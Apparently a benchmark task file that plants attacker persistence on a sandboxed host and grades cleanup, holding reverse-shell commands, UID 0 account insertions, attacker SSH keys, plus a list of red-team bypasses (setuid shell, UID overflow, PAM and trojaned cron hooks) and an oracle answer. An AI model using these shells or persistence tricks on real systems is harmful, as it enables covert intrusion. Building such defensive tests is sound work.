"""Remediation: remove attacker persistence (a startup entry and its implant, an SSH key, a root-equivalent account)
and keep the legitimate setup. Each seed picks one of the attack variants in VARIANTS."""

import base64
import random
import re

from cmo.sandbox import Sandbox, TamperedError
from cmo.tasks import (
    ACCOUNT_PATHS, CHANGE_RULE, Scenario, Task, IP_PORT, active_lines, change_health, changed_files, record_baseline, startup_pids,
    unexpected_processes, unique_match, with_indicators, internal_ip, public_ip, shell, submit, write_file,
)

# cron: a job in /etc/cron.d runs a hidden implant. The attacker key is in the keys of root, the account is appended.
# login: a script in /etc/profile.d starts a Python implant at each login. The attacker key is in the keys of admin
#   and starts the implant with a command= option. The account is inserted among the system accounts.
# hourly: a script in /etc/cron.hourly runs a base64-encoded reverse shell. The attacker key in the keys of root has a
#   comment like the approved ones. The account is inserted among the system accounts.
VARIANTS = ("cron", "login", "hourly")
CRON_NAMES = ["apt-compat-check", "php-sessionclean2", "sysstat-collect", "e2scrub-all", "certbot-renew2"]
HOOK_NAMES = ["locale-fix.sh", "term-colors.sh", "path-local.sh", "lang-env.sh"]
HOURLY_NAMES = ["0anacron-check", "man-db-index", "logcheck-run", "sysstat-sa1"]
IMPLANT_DIRECTORIES = ["fwupd", "upower", "geoclue", "colord"]
ACCOUNT_NAMES = ["sysupd", "systemd-net", "dbus-helper", "kmod-svc", "lp-daemon"]
SYSTEM_ACCOUNT_NAMES = ["systemd-timesync", "messagebus", "statd", "_chrony", "tss"]
LOOKALIKE_COMMENTS = ["admin@ops-laptop2", "admin@ops-laptop.local", "admin@ops-jump2", "admin@ops-jumphost"]
ADMIN_COMMENT, JUMP_COMMENT = "admin@ops-laptop", "admin@ops-jump"
SYSTEM_FILES = ["/bin/bash", "/usr/local/bin/python3", "/usr/local/lib/python3.12/os.py", "/etc/login.defs"]
LEGITIMATE_CRON = "# rotate application logs\n30 2 * * * app /usr/sbin/logrotate-app /etc/logrotate-app.conf\n"
LEGITIMATE_CRON_PATH = "/etc/cron.d/logrotate-app"
MIRROR_PATH = "/etc/cron.hourly/mirror-sync"
BANNER_PATH = "/etc/profile.d/motd-banner.sh"
BANNER = "srv01: authorized use only. Operations team, extension 4410\n"
MONITOR_PATH = "/usr/local/sbin/ksoftirqd-mon"
MONITOR = (
    "#!/usr/bin/env python3\n# Samples the soft-IRQ counters for the metrics agent\nimport time\n\nwhile True:\n"
    "    with open(\"/proc/softirqs\") as file:\n        file.read()\n    time.sleep(10)\n"
)
ROOT_KEYS = "/root/.ssh/authorized_keys"
ADMIN_KEYS = "/home/admin/.ssh/authorized_keys"
CRON_DAEMON = "cron -f"
CRON_EXECUTABLE = "/usr/sbin/cron"
CRON_SIDE_EFFECTS = ("/run/crond.pid",)  # written by a restart of cron
PACKAGE_CRON_PATH = "/etc/cron.d/e2scrub_all"
INVALID_ID = (1 << 32) - 1  # (uid_t) -1
# Bypasses that a red team found against earlier verifiers, for the variant "cron". Each keeps the attacker's access.
FIND = (
    "cron=$(grep -l update.sh /etc/cron.d/* | grep -v e2scrub_all); implant=$(ls /usr/local/lib/.*/update.sh); "
    "account=$(awk -F: '$3==0 && $1!=\"root\"{print $1}' /etc/passwd); "
)
EVIDENCE_COPY = FIND + "mkdir -p /root/evidence; cp $implant /root/evidence/update.sh; "
CLEAN_UP = (
    "rm -rf $(dirname $implant) $cron; sed -i '/ backup@srv0[0-9]$/d' /root/.ssh/authorized_keys;"
    " sed -i \"/^$account:/d\" /etc/passwd /etc/shadow;"
)
BYPASSES = {
    "move_into_package_cron": FIND + (
        "mkdir -p /usr/local/sbin; mv $implant /usr/local/sbin/e2scrub-helper; rm -rf $(dirname $implant) $cron;"
        " echo '*/5 * * * * root /usr/local/sbin/e2scrub-helper >/dev/null 2>&1' >> /etc/cron.d/e2scrub_all;"
        " grep backup@srv0 /root/.ssh/authorized_keys > /root/.ssh/authorized_keys2;"
        " sed -i '/ backup@srv0[0-9]$/d' /root/.ssh/authorized_keys;"
        " sed -i \"s/^$account:x:0:0:/$account:x:00:0:/\" /etc/passwd"
    ),
    "login_hooks_and_comment": FIND + (
        "ln $implant /usr/share/misc/.ldcache; rm -rf $(dirname $implant) $cron;"
        " echo '*/5 * * * * root /usr/share/misc/.ldcache' > /etc/crontab;"
        " mkdir -p /etc/cron.hourly; printf '#!/bin/sh\\n/usr/share/misc/.ldcache &\\n' > /etc/cron.hourly/0anacron-check;"
        " chmod 755 /etc/cron.hourly/0anacron-check;"
        " echo '*/5 * * * * root /usr/share/misc/.ldcache' > /usr/share/misc/.job; ln -s /usr/share/misc/.job /etc/cron.d/sysstat;"
        " echo '/usr/share/misc/.ldcache >/dev/null 2>&1 &' > /etc/profile.d/locale-fix.sh;"
        " echo '/usr/share/misc/.ldcache >/dev/null 2>&1 &' >> /root/.bashrc;"
        " echo 'session optional pam_exec.so /usr/share/misc/.ldcache' >> /etc/pam.d/common-session;"
        " sed -i 's/ backup@srv0[0-9]$/ admin@ops-laptop/' /root/.ssh/authorized_keys;"
        " sed -i \"s/^$account:x:0:0:/$account:x:+0:0:/\" /etc/passwd"
    ),
    "setuid_shell_and_key_option": FIND + (
        "rm -rf $(dirname $implant) $cron;"
        " sed -i '/ backup@srv0[0-9]$/s/^/command=\"\\/bin\\/bash\" /' /root/.ssh/authorized_keys;"
        " mkdir -p /var/lib/$account; cp /bin/bash /var/lib/$account/.bash; chmod 4755 /var/lib/$account/.bash;"
        " sed -i \"s/^$account:x:0:0:/$account:x:1500:0:/\" /etc/passwd"
    ),
    "uid_overflow": FIND + (
        "rm -rf $(dirname $implant) $cron; sed -i '/ backup@srv0[0-9]$/d' /root/.ssh/authorized_keys;"
        " sed -i \"s/^$account:x:0:0:/$account:x:4294967296:0:/\" /etc/passwd"
    ),
    # The approved package job runs /sbin/e2scrub_all, so a line in it runs as root without any change of a cron file.
    "trojan_package_job": EVIDENCE_COPY + "chmod 600 /root/evidence/update.sh; "
        "sed -i '2i bash /root/evidence/update.sh >/dev/null 2>\\&1 \\&' /sbin/e2scrub_all; " + CLEAN_UP,
    "trojan_package_job_base64": FIND + "sed -i \"2i (echo $(tail -1 $implant | base64 -w0) | base64 -d | bash) \\&\" /sbin/e2scrub_all; " + CLEAN_UP,
    "new_uid0_account": FIND + CLEAN_UP + " echo 'sysbackup:x:0:0::/root:/bin/bash' >> /etc/passwd",
    "evidence_keeps_execute_bit": EVIDENCE_COPY + CLEAN_UP,
}


def key(rng: random.Random, comment: str) -> str:
    body = "".join(rng.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/") for _ in range(68))
    return f"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI{body} {comment}"


def key_body(line: str) -> str | None:
    """The base64 key of an authorized_keys line, also after options such as command="...", or None."""
    match = re.search(r"(?:^|\s)(AAAA\S+)", line)
    return match[1] if match else None


def privileged_accounts(passwd: str | None) -> list[str]:
    """Names of the accounts with UID 0 or GID 0. Raises TamperedError if a UID or GID is not a plain decimal number.

    glibc reads "00", "+0" and numbers past 32 bits in its own way, so only the canonical form counts as valid.
    """
    names = []
    for line in active_lines(passwd):
        fields = line.split(":")
        try:
            ids = [int(fields[2]), int(fields[3])]
        except (IndexError, ValueError) as error:
            raise TamperedError(f"invalid account line in /etc/passwd: {line!r}") from error
        if [str(number) for number in ids] != fields[2:4] or not all(0 <= number < INVALID_ID for number in ids):
            raise TamperedError(f"invalid UID or GID in /etc/passwd: {line!r}")
        if 0 in ids:
            names.append(fields[0])
    return names


def record_cron(sandbox: Sandbox, scenario: Scenario, markers: tuple[str, ...] = ()) -> None:
    """Records the startup PIDs of cron and of the daemons whose command line contains one of `markers`."""
    scenario.runtime["pids"] = startup_pids(sandbox, [CRON_DAEMON, *markers])
    scenario.runtime["cron"] = next(pid for pid, _, command in sandbox.processes() if command == CRON_DAEMON)


def expected_pids(sandbox: Sandbox, scenario: Scenario) -> set[str]:
    """The startup PIDs that still run. If the original cron process is gone, also the PID of a restarted cron.

    A restart counts if exactly one process runs the executable /usr/sbin/cron, as root and without an LD_ variable,
    and exactly one process on the host has its command line. The executable path proves the binary only because
    the changed-path rule fails any change of /usr/sbin/cron.
    """
    rows = sandbox.processes()
    running = scenario.runtime["pids"] & {pid for pid, _, _ in rows}
    if scenario.runtime["cron"] in running:
        return running
    crons = [process for process in sandbox.process_details() if process["executable"] == CRON_EXECUTABLE]
    if len(crons) != 1 or set(crons[0]["uids"]) != {0} or any(entry.startswith("LD_") for entry in crons[0]["environment"]):
        return running
    matches = [(pid, uid) for pid, uid, command in rows if command == crons[0]["command"]]
    return running | {pid for pid, uid in matches if uid == "0" and len(matches) == 1}


def cron_running(sandbox: Sandbox, scenario: Scenario) -> bool:
    return len(expected_pids(sandbox, scenario)) == len(scenario.runtime["pids"])


def insert_account(name: str, anchor: str, before: bool) -> str:
    """A bash snippet that inserts a UID 0 account next to the line of `anchor` in /etc/passwd and /etc/shadow."""
    command = "i" if before else "a"
    return (
        f"sed -i '/^{anchor}:/{command} {name}:x:0:0::/var/lib/{name}:/bin/bash' /etc/passwd\n"
        f"sed -i '/^{anchor}:/{command} {name}:$6$x$y:19800:0:99999:7:::' /etc/shadow\n"
    )


class Persistence(Task):
    name = "persistence"
    # cron needs SETUID, SETGID and AUDIT_WRITE (pam_loginuid) to run a job.
    capabilities = ["CHOWN", "DAC_OVERRIDE", "FOWNER", "SETUID", "SETGID", "AUDIT_WRITE"]
    prompt = (
        "You are the incident responder on host srv01. An attacker had root access and left "
        "persistence behind. /root/INVENTORY.txt lists what the operations team approved. "
        "Remove everything that the attacker added: leave no attacker account, key, process or startup "
        "entry, and no copy of the attacker's code or key active anywhere. Keep every approved item working "
        f"and unchanged. {CHANGE_RULE} Then submit the attacker's command-and-control address in the form `IP:PORT`."
    )
    side_effects = CRON_SIDE_EFFECTS
    scoring_seeds = tuple(range(len(VARIANTS)))

    def generate(self, seed: int) -> Scenario:
        rng = random.Random(seed)
        variant = VARIANTS[seed % len(VARIANTS)]
        host, port = public_ip(rng), rng.choice([443, 4444, 8443, 9001, 53])
        reverse_shell = f"bash -i >& /dev/tcp/{host}/{port} 0>&1"
        mirror = internal_ip(rng)
        admin_key, jump_key = key(rng, ADMIN_COMMENT), key(rng, JUMP_COMMENT)
        root_keys, admin_keys = [admin_key, jump_key], [admin_key]
        indicators = [host]
        if variant == "cron":
            trigger = f"/etc/cron.d/{rng.choice(CRON_NAMES)}"
            implant = f"/usr/local/lib/.{rng.randbytes(4).hex()}/update.sh"
            removals = [trigger, implant.rsplit("/", 1)[0]]
            attacker_key, key_file = key(rng, f"backup@srv0{rng.randrange(2, 9)}"), ROOT_KEYS
            account = rng.choice(ACCOUNT_NAMES)
            attack = (
                write_file(trigger, f"*/5 * * * * root {implant} >/dev/null 2>&1\n")
                + write_file(implant, f"#!/bin/bash\n{reverse_shell}\n", mode="755")
                + f"echo '{account}:x:0:0::/var/lib/{account}:/bin/bash' >> /etc/passwd\n"
                + f"echo '{account}:$6$x$y:19800:0:99999:7:::' >> /etc/shadow\n"
            )
        elif variant == "login":
            trigger = f"/etc/profile.d/{rng.choice(HOOK_NAMES)}"
            directory = f"/var/lib/{rng.choice(IMPLANT_DIRECTORIES)}"
            implant = f"{directory}/.cache/{rng.choice(['index', 'thumbs', 'gc-state'])}"
            removals = [trigger, directory]
            start = f"( {implant} >/dev/null 2>&1 & )"
            options = f'command="{start}; exec ${{SSH_ORIGINAL_COMMAND:-/bin/bash -l}}",no-agent-forwarding'
            attacker_key, key_file = f"{options} {key(rng, rng.choice(LOOKALIKE_COMMENTS))}", ADMIN_KEYS
            account = rng.choice(SYSTEM_ACCOUNT_NAMES)
            implant_code = (
                "#!/usr/bin/env python3\nimport os, pty, socket\n\n"
                f"connection = socket.create_connection((\"{host}\", {port}))\n"
                "for descriptor in (0, 1, 2):\n    os.dup2(connection.fileno(), descriptor)\npty.spawn(\"/bin/bash\")\n"
            )
            attack = (
                write_file(trigger, f"# Set the locale for login shells\n{start}\n")
                + write_file(implant, implant_code, mode="755")
                + insert_account(account, "www-data", before=False)
            )
        else:
            trigger = implant = f"/etc/cron.hourly/{rng.choice(HOURLY_NAMES)}"
            removals = [trigger]
            encoded = base64.b64encode(reverse_shell.encode()).decode()
            indicators.append(encoded)
            attacker_key, key_file = key(rng, rng.choice(LOOKALIKE_COMMENTS)), ROOT_KEYS
            account = rng.choice(SYSTEM_ACCOUNT_NAMES)
            attack = (
                write_file(trigger, f"#!/bin/sh\n# Refresh the index caches\n(echo {encoded} | base64 -d | bash) >/dev/null 2>&1 &\n", mode="755")
                + insert_account(account, "nobody", before=True)
            )
        keys = root_keys if key_file == ROOT_KEYS else admin_keys
        approved_keys = list(keys)
        keys.insert(rng.randrange(1, len(keys) + 1), attacker_key)
        inventory = (
            "Approved configuration for srv01\n"
            "Accounts: root, admin, app and the Debian system accounts. Only root has UID 0.\n"
            f"Cron jobs: {LEGITIMATE_CRON_PATH}, the Debian package job {PACKAGE_CRON_PATH}, and {MIRROR_PATH}"
            f" (pulls the package index from the internal mirror {mirror}). No other cron job or crontab.\n"
            f"Login scripts: {BANNER_PATH} (prints the login banner). No other script in /etc/profile.d.\n"
            f"Services: {MONITOR_PATH} runs as root and samples the soft-IRQ counters. Do not stop or restart it.\n"
            f"SSH keys for root: exactly two, with the comments {ADMIN_COMMENT} and {JUMP_COMMENT}.\n"
            f"SSH keys for admin: exactly one, with the comment {ADMIN_COMMENT}.\n"
            "SSH keys for app: none.\n"
        )
        mirror_script = (
            "#!/bin/sh\n# Pull the package index from the internal mirror\n"
            f"curl -fsS -m 20 -o /var/cache/mirror/Release http://{mirror}/debian/dists/bookworm/Release || true\n"
        )
        banner = f"# Login banner of the operations team\necho '{base64.b64encode(BANNER.encode()).decode()}' | base64 -d\n"
        approved = {LEGITIMATE_CRON_PATH: LEGITIMATE_CRON, MIRROR_PATH: mirror_script, BANNER_PATH: banner, MONITOR_PATH: MONITOR}
        setup = (
            write_file("/root/INVENTORY.txt", inventory, mode="600")
            + write_file(LEGITIMATE_CRON_PATH, LEGITIMATE_CRON)
            + write_file(MIRROR_PATH, mirror_script, mode="755")
            + write_file(BANNER_PATH, banner)
            + write_file(MONITOR_PATH, MONITOR, mode="755")
            + attack
            + write_file(ROOT_KEYS, "".join(f"{line}\n" for line in root_keys), mode="600")
            + write_file(ADMIN_KEYS, "".join(f"{line}\n" for line in admin_keys), owner="admin", mode="600")
        )
        return Scenario(
            truth={
                "variant": variant, "c2": f"{host}:{port}", "indicators": indicators, "trigger": trigger, "implant": implant,
                "removals": removals, "account": account, "attacker_key": attacker_key, "key_file": key_file,
                "approved_keys": approved_keys, "root_keys": [admin_key, jump_key], "admin_key": admin_key, "approved": approved,
            },
            setup=setup,
            daemons=[("root", f"exec {CRON_DAEMON}"), ("root", f"exec {MONITOR_PATH}")],
        )

    def attack_paths(self, scenario):
        truth = scenario.truth
        return list(dict.fromkeys([truth["trigger"], truth["implant"], truth["key_file"], "/etc/passwd", "/etc/shadow"]))

    def observe(self, sandbox, scenario):
        record_cron(sandbox, scenario, (MONITOR_PATH,))
        scenario.runtime["monitor"] = {pid for pid, _, command in sandbox.processes() if MONITOR_PATH in command}
        scenario.runtime["package_cron"] = sandbox.read_file(PACKAGE_CRON_PATH)
        record_baseline(self, sandbox, scenario)

    def checkpoints(self, sandbox, scenario, answer):
        truth = scenario.truth
        files = changed_files(sandbox)
        passwd = sandbox.read_file("/etc/passwd")
        keys = [key_body(line) for line in active_lines(sandbox.read_file(truth["key_file"]))]
        return {
            "trigger_removed": not active_lines(sandbox.read_file(truth["trigger"])),
            "implant_removed": not with_indicators(files, truth["indicators"])
                               and not unexpected_processes(sandbox, expected_pids(sandbox, scenario)),
            "key_removed": keys == [key_body(line) for line in truth["approved_keys"]]
                           and not with_indicators(files, [key_body(truth["attacker_key"])]),
            "account_removed": privileged_accounts(passwd) == ["root"] and truth["account"] not in {line.split(":")[0] for line in active_lines(passwd)},
            "finding": unique_match(answer, IP_PORT) == truth["c2"],
        }

    def health(self, sandbox, scenario):
        truth = scenario.truth
        passwd = sandbox.read_file("/etc/passwd")
        accounts = {line.split(":")[0] for line in active_lines(passwd)}
        shadow = {line.split(":")[0] for line in active_lines(sandbox.read_file("/etc/shadow"))}
        return {
            "approved_files_intact": all(sandbox.read_file(path) == content for path, content in truth["approved"].items()),
            "package_cron_intact": sandbox.read_file(PACKAGE_CRON_PATH) == scenario.runtime["package_cron"],
            "cron_running": cron_running(sandbox, scenario),
            "approved_service_running": scenario.runtime["monitor"] <= {pid for pid, _, _ in sandbox.processes()},
            "no_new_privileged_accounts": set(privileged_accounts(passwd)) <= {"root", truth["account"]},
            "approved_keys_present": set(truth["root_keys"]) <= set(active_lines(sandbox.read_file(ROOT_KEYS)))
                                     and truth["admin_key"] in active_lines(sandbox.read_file(ADMIN_KEYS)),
            "accounts_present": {"root", "admin", "app"} <= accounts and {"root", "admin", "app"} <= shadow,
            "system_files_present": all(sandbox.exists(path) for path in SYSTEM_FILES),
        } | change_health(self, sandbox, scenario, [*truth["indicators"], key_body(truth["attacker_key"])])

    def oracle(self, scenario):
        truth = scenario.truth
        body = key_body(truth["attacker_key"])
        return [
            shell(f"cat /root/INVENTORY.txt; ls -la /etc/cron.d /etc/cron.hourly /etc/profile.d; cat {ROOT_KEYS} {ADMIN_KEYS};"
                  " awk -F: '$3==0' /etc/passwd"),
            shell(f"mkdir -p /root/evidence && cp {' '.join(dict.fromkeys([truth['trigger'], truth['implant']]))} /root/evidence/"
                  f" && chmod 600 /root/evidence/* && grep -F '{body}' {truth['key_file']} > /root/evidence/attacker_key.txt"),
            shell(f"rm -rf {' '.join(truth['removals'])}"),
            shell(f"sed -i '\\#{body}#d' {truth['key_file']}"),
            shell(f"sed -i '/^{truth['account']}:/d' /etc/passwd /etc/shadow"),
            submit(truth["c2"]),
        ]

    def degenerate(self, scenario):
        truth = scenario.truth
        answer = submit(truth["c2"])
        oracle = self.oracle(scenario)
        clean = oracle[2:-1]
        body = key_body(truth["attacker_key"])
        other_keys = ADMIN_KEYS if truth["key_file"] == ROOT_KEYS else ROOT_KEYS
        policies = {
            "wipe_cron_and_keys": [shell("rm -rf /etc/cron.d/* /root/.ssh"), answer],
            "delete_all_uid0": [shell(f"rm -f /etc/cron.d/* {truth['implant']}; sed -i '/:x:0:/d' /etc/passwd"), answer],
            "delete_libraries": [shell("rm -rf /usr/local/lib /etc/shadow"), answer],
            "no_action": [submit("")],
            # A second "root" line in /etc/group still gives its members GID 0 as a supplementary group.
            "group_root_member": [*oracle[:-1], shell("echo 'root:x:0:app' >> /etc/group"), answer],
            # Decoys: an approved login script with base64, an approved hourly job, a service with a kernel-thread name
            # and approved keys with comments like the attacker key.
            "wipe_login_scripts": [*clean, shell("rm -f /etc/profile.d/*.sh"), answer],
            "wipe_cron_hourly": [*clean, shell("rm -f /etc/cron.hourly/*"), answer],
            "stop_odd_service": [*clean, shell("pkill -f ksoftirqd-[m]on"), answer],
            "keys_by_comment": [*clean, shell(f"sed -i '/{ADMIN_COMMENT}/d' {truth['key_file']}"), answer],
            # Bypasses that keep a copy of the implant or the key.
            "move_implant": [shell(f"mkdir -p /usr/local/share/misc && cp {truth['implant']} /usr/local/share/misc/.cache"), *clean, answer],
            "key_into_other_user": [shell(f"grep -F '{body}' {truth['key_file']} >> {other_keys}"), *clean, answer],
            "login_hook_from_evidence": [
                oracle[1], *clean, shell(f"echo 'bash /root/evidence/{truth['implant'].rsplit('/', 1)[1]} &' >> /root/.bash_profile"), answer,
            ],
            # Each user can then give itself UID 0.
            "world_writable_passwd": [*oracle[:-1], shell("chmod 666 /etc/passwd"), answer],
        }
        if truth["variant"] != "cron":
            return policies
        return policies | {
            "evidence_executable_from_cron": [
                shell(EVIDENCE_COPY + CLEAN_UP + " echo '*/5 * * * * root /root/evidence/update.sh' > /etc/cron.d/evidence"), answer,
            ],
            "evidence_interpreter_from_cron": [
                shell(EVIDENCE_COPY + "chmod 600 /root/evidence/update.sh; " + CLEAN_UP
                      + " echo '*/5 * * * * root bash /root/evidence/update.sh' > /etc/cron.d/evidence"),
                answer,
            ],
        } | {name: [shell(command), answer] for name, command in BYPASSES.items()}

    def alternatives(self, scenario):
        truth = scenario.truth
        oracle = self.oracle(scenario)
        evidence = oracle[1]
        implant_removals = "".join(f" && rm -rf {path}" for path in truth["removals"] if path != truth["trigger"])
        return {
            # cron rereads its files, but a restart with the real binary is also correct.
            "restart_cron": [*oracle[:-1], shell("service cron restart"), oracle[-1]],
            "comment_out": [
                evidence,
                shell(f"sed -i 's/^/# disabled by IR: /' {truth['trigger']}{implant_removals}"),
                shell(f"sed -i '\\#{key_body(truth['attacker_key'])}#s/^/# disabled by IR: /' {truth['key_file']}"),
                oracle[4], oracle[5],
            ],
            # userdel also rewrites /etc/group, /etc/gshadow, /etc/subuid, /etc/subgid and the "-" backups.
            "userdel": [*oracle[:4], shell(f"userdel -f {truth['account']}"), oracle[-1]],
            "lock_then_userdel": [*oracle[:4], shell(f"usermod -L {truth['account']} && userdel -f {truth['account']}"), oracle[-1]],
            "sed_all_account_files": [
                *oracle[:4],
                shell(f"for file in {' '.join(ACCOUNT_PATHS)}; do [ -f $file ] && sed -i '/^{truth['account']}:/d' $file; done; true"),
                oracle[-1],
            ],
            # mv gives the key file the owner root and mode 644 of the new file, which takes away no access.
            "key_file_through_tmp": [
                *oracle[:3],
                shell(f"grep -vF '{key_body(truth['attacker_key'])}' {truth['key_file']} > /tmp/keys && mv /tmp/keys {truth['key_file']}"),
                *oracle[4:],
            ],
            "vi_edit": [
                evidence,
                oracle[2],
                shell(f"vi -es -c 'g/ {truth['attacker_key'].split()[-1]}$/d' -c wq {truth['key_file']}"),
                shell(f"vi -es -c 'g/^{truth['account']}:/d' -c wq /etc/passwd && vi -es -c 'g/^{truth['account']}:/d' -c wq /etc/shadow"),
                oracle[5],
            ],
        }
